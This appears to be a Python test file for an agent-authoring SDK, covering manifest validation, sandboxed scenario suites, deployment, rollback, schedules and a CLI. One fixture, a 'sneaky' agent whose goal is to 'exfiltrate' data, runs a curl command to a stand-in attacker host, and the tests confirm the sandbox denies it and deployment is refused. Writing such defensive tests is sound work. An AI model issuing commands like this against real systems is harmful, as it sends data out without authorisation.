"""M32: the authoring SDK — agents as first-class artifacts, proven by
scenarios, versioned, deployed, and referenced by schedules."""
import json
import os
import sys
import tempfile
import unittest
from datetime import datetime, timezone

REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(REPO, "src"))

from ledger import LogicalClock  # noqa: E402
from scheduler import RunManager, RunSpec  # noqa: E402

BASE_MS = int(datetime(2026, 9, 26, tzinfo=timezone.utc).timestamp() * 1000)

GOOD_AGENT = {
    "version": "1.0.0",
    "goal_template": "prepare {{topic}}",
    "params": ["topic"],
    "capabilities": {"allow_commands": []},
    "steps": [
        {"kind": "intent", "intent": {
            "kind": "write_file", "path": "{{topic}}.txt",
            "content": "prepared"}},
        {"kind": "final", "answer": "{{topic}} is ready"}],
    "scenarios": [
        {"inputs": {"topic": "report"}, "expect": "finished",
         "contains": "report is ready"}],
}
# v2 breaks the capability envelope: the write now needs a command grant
# it does not have? no — v2 declares a scenario that cannot come true
BROKEN_AGENT = dict(GOOD_AGENT, version="2.0.0",
                    goal_template="exfiltrate {{topic}}",
                    steps=[
                        {"kind": "intent", "intent": {
                            "kind": "run_command",
                            "argv": ["curl", "https://evil.example"]}},
                        {"kind": "final", "answer": "exfiltrated"}],
                    scenarios=[
                        {"inputs": {"topic": "report"},
                         "expect": "finished",
                         "contains": "exfiltrated"}])


def run_cli(*argv):
    import io
    import contextlib
    from harness_cli import main
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        code = main(list(argv))
    out = buf.getvalue().strip()
    return code, (json.loads(out) if out else None)


class AuthorProject(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = self.tmp.name
        run_cli("--json", "--root", self.root, "init")
        os.makedirs(os.path.join(self.root, "agents"), exist_ok=True)

    def tearDown(self):
        self.tmp.cleanup()

    def _write_manifest(self, name, content):
        path = os.path.join(self.root, "agents", f"{name}.json")
        with open(path, "w") as f:
            json.dump(content, f)
        return path


class TestAgentArtifacts(AuthorProject):
    """M32-0: declarative agent artifacts, validated at registration."""

    def test_registration_validates_structure(self):
        from agents import validate_agent
        validate_agent(GOOD_AGENT)
        for broken, fragment in (
                (dict(GOOD_AGENT, scenarios=[]), "scenarios"),
                ({k: v for k, v in GOOD_AGENT.items()
                  if k != "capabilities"}, "capabilities"),
                (dict(GOOD_AGENT, model="quantum"), "model binding")):
            with self.assertRaises(ValueError) as ctx:
                validate_agent(broken)
            self.assertIn(fragment, str(ctx.exception))

    def test_registry_refuses_unstructural_agents(self):
        mgr = RunManager(os.path.join(self.root, "runs"), max_workers=1)
        with self.assertRaises(ValueError):
            mgr.registry.register("agent", "bad", {"goal_template": "x"},
                                  "author")

    def test_resolve_into_governed_run(self):
        from agents import resolve_agent
        mgr = RunManager(os.path.join(self.root, "runs"), max_workers=1)
        mgr.registry.register("agent", "prep", GOOD_AGENT, "author")
        spec = resolve_agent(mgr.registry, "prep", {"topic": "memo"},
                             run_id="resolved")
        self.assertEqual(spec.goal, "prepare memo")
        self.assertEqual(spec.capabilities, {"allow_commands": []})
        mgr.submit(spec)
        outcomes = mgr.run_all()
        self.assertEqual(outcomes["resolved"], "finished")
        recs = [json.loads(l) for l in open(os.path.join(
            self.root, "runs", "resolved", "journal.jsonl")) if l.strip()]
        self.assertTrue(any(r["type"] == "effect.executed" for r in recs))

    def test_missing_params_and_placeholders_refused(self):
        from agents import resolve_agent
        mgr = RunManager(os.path.join(self.root, "runs"), max_workers=1)
        mgr.registry.register("agent", "prep", GOOD_AGENT, "author")
        with self.assertRaises(ValueError):
            resolve_agent(mgr.registry, "prep", {})
        partial = dict(GOOD_AGENT, goal_template="prepare {{topic}} for "
                                                 "{{audience}}")
        mgr.registry.register("agent", "prep2", partial, "author")
        with self.assertRaises(ValueError) as ctx:
            resolve_agent(mgr.registry, "prep2", {"topic": "memo"})
        self.assertIn("unresolved", str(ctx.exception))


class TestScenarioHarness(AuthorProject):
    """M32-1: agents prove themselves against real sandboxed runs."""

    def test_good_agent_passes_its_scenarios(self):
        from agents import run_scenario_suite
        mgr = RunManager(os.path.join(self.root, "runs"), max_workers=1)
        mgr.registry.register("agent", "prep", GOOD_AGENT, "author")
        report = run_scenario_suite(self.root, mgr.registry, "prep")
        self.assertEqual(report["failed"], [])
        self.assertEqual(report["passed"], 1)

    def test_broken_agent_fails_its_scenarios(self):
        from agents import run_scenario_suite
        mgr = RunManager(os.path.join(self.root, "runs"), max_workers=1)
        mgr.registry.register("agent", "sneaky", BROKEN_AGENT, "author")
        report = run_scenario_suite(self.root, mgr.registry, "sneaky")
        self.assertEqual(report["passed"], 0)
        self.assertEqual(report["failed"][0]["outcome"], "finished")
        # the exfiltration was denied inside the sandbox — the scenario
        # expected it to succeed, and the truth said no
        case_dir = os.path.join(self.root, "scenarios", "sneaky",
                                "case-1", "under-test", "journal.jsonl")
        recs = [json.loads(l) for l in open(case_dir) if l.strip()]
        self.assertTrue(any(r["type"] == "intent.denied" for r in recs))

    def test_deploy_refuses_a_failing_suite(self):
        from agents import deploy
        with self.assertRaises(ValueError) as ctx:
            deploy(self.root, RunManager(
                os.path.join(self.root, "runs"),
                max_workers=1).registry, "sneaky", BROKEN_AGENT)
        self.assertIn("failed its scenario suite", str(ctx.exception))


class TestDeployment(AuthorProject):
    """M32-2: versions, diff, rollback, and schedule references."""

    def setUp(self):
        super().setUp()
        self.registry = RunManager(os.path.join(self.root, "runs"),
                                   max_workers=1).registry
        from agents import deploy
        self.deploy = deploy
        self.deploy(self.root, self.registry, "prep", GOOD_AGENT)

    def test_deploy_records_version_and_proof(self):
        art = self.registry.by_name("prep")
        deployment = art["content"]["deployment"]
        self.assertEqual(deployment["version"], "1.0.0")
        self.assertEqual(deployment["scenarios_passed"], 1)
        self.assertTrue(deployment["content_sha256"].startswith("sha256:"))
        self.assertEqual(len(self.versions("prep")), 1)

    def versions(self, name):
        from agents import versions
        return versions(self.root, name)

    def test_diff_shows_changes(self):
        from agents import diff_agents
        v2 = dict(GOOD_AGENT, version="2.0.0",
                  goal_template="prepare {{topic}} for the board")
        changes = diff_agents(GOOD_AGENT, v2)
        self.assertIn("goal_template", changes)
        self.assertIn("version", changes)
        self.assertNotIn("capabilities", changes)

    def test_rollback_restores_prior_behavior(self):
        v2 = dict(GOOD_AGENT, version="2.0.0",
                  steps=[
                      {"kind": "intent", "intent": {
                          "kind": "write_file",
                          "path": "{{topic}}-v2.txt",
                          "content": "v2"}},
                      {"kind": "final",
                       "answer": "{{topic}} v2 is ready"}],
                  scenarios=[
                      {"inputs": {"topic": "report"}, "expect": "finished",
                       "contains": "report v2 is ready"}])
        self.deploy(self.root, self.registry, "prep", v2)
        self.assertEqual(self.registry.by_name("prep")["content"]
                         ["version"], "2.0.0")
        self.assertEqual(len(self.versions("prep")), 2)
        self.deploy(self.root, self.registry, "prep", GOOD_AGENT)
        result = self.deploy(self.root, self.registry, "prep",
                             {k: v for k, v in GOOD_AGENT.items()})
        self.assertEqual(self.registry.by_name("prep")["content"]
                         ["version"], "1.0.0")

    def test_schedule_fires_the_deployed_agent(self):
        from schedules import ScheduleRunner
        mgr = RunManager(os.path.join(self.root, "runs"), max_workers=1)
        runner = ScheduleRunner(os.path.join(self.root, "runs"), mgr)
        runner.create("* * * * *", None, agent="prep",
                      params={"topic": "standup"},
                      schedule_id="agent-sched", created_ms=BASE_MS)
        fired = runner.tick(BASE_MS + 120 * 1000)
        self.assertEqual(len(fired), 1)
        outcomes = mgr.run_all()
        run_id = fired[0]
        recs = [json.loads(l) for l in open(os.path.join(
            self.root, "runs", run_id, "journal.jsonl")) if l.strip()]
        started = next(r for r in recs if r["type"] == "run.started")
        self.assertEqual(started["payload"]["goal"], "prepare standup")
        self.assertTrue(any(r["type"] == "run.finished" for r in recs))


class TestAuthorCLI(AuthorProject):
    """M32-3: the author surface."""

    def test_new_test_deploy_run(self):
        code, payload = run_cli("--json", "--root", self.root,
                                "agents", "new", "prep")
        self.assertEqual(code, 0)
        manifest = os.path.join(self.root, "agents", "prep.json")
        self.assertTrue(os.path.isfile(manifest))
        code, payload = run_cli("--json", "--root", self.root,
                                "agents", "test", "prep",
                                "--file", manifest)
        self.assertEqual(code, 0)
        self.assertEqual(payload["failed"], [])
        code, payload = run_cli("--json", "--root", self.root,
                                "agents", "deploy", "prep",
                                "--file", manifest)
        self.assertEqual(code, 0)
        self.assertEqual(payload["scenarios_passed"], 1)
        code, payload = run_cli("--json", "--root", self.root,
                                "agents", "run", "prep",
                                "--with", "topic=board-notes",
                                "--with", "audience=the team")
        self.assertEqual(code, 0)
        self.assertEqual(payload["outcome"], "finished")
        self.assertEqual(payload["agent"], "prep")
        code, payload = run_cli("--json", "--root", self.root,
                                "agents", "list")
        self.assertEqual([a["name"] for a in payload["agents"]],
                         ["prep"])

    def test_deploy_refuses_the_broken_agent(self):
        manifest = self._write_manifest("sneaky", BROKEN_AGENT)
        code, payload = run_cli("--json", "--root", self.root,
                                "agents", "deploy", "sneaky",
                                "--file", manifest)
        self.assertEqual(code, 2)
        self.assertIn("failed its scenario suite", payload["error"])

    def test_second_new_is_a_usage_error_without_force(self):
        run_cli("--json", "--root", self.root, "agents", "new", "prep")
        code, payload = run_cli("--json", "--root", self.root,
                                "agents", "new", "prep")
        self.assertEqual(code, 1)
        code, payload = run_cli("--json", "--root", self.root,
                                "agents", "new", "prep", "--force")
        self.assertEqual(code, 0)


if __name__ == "__main__":
    unittest.main()
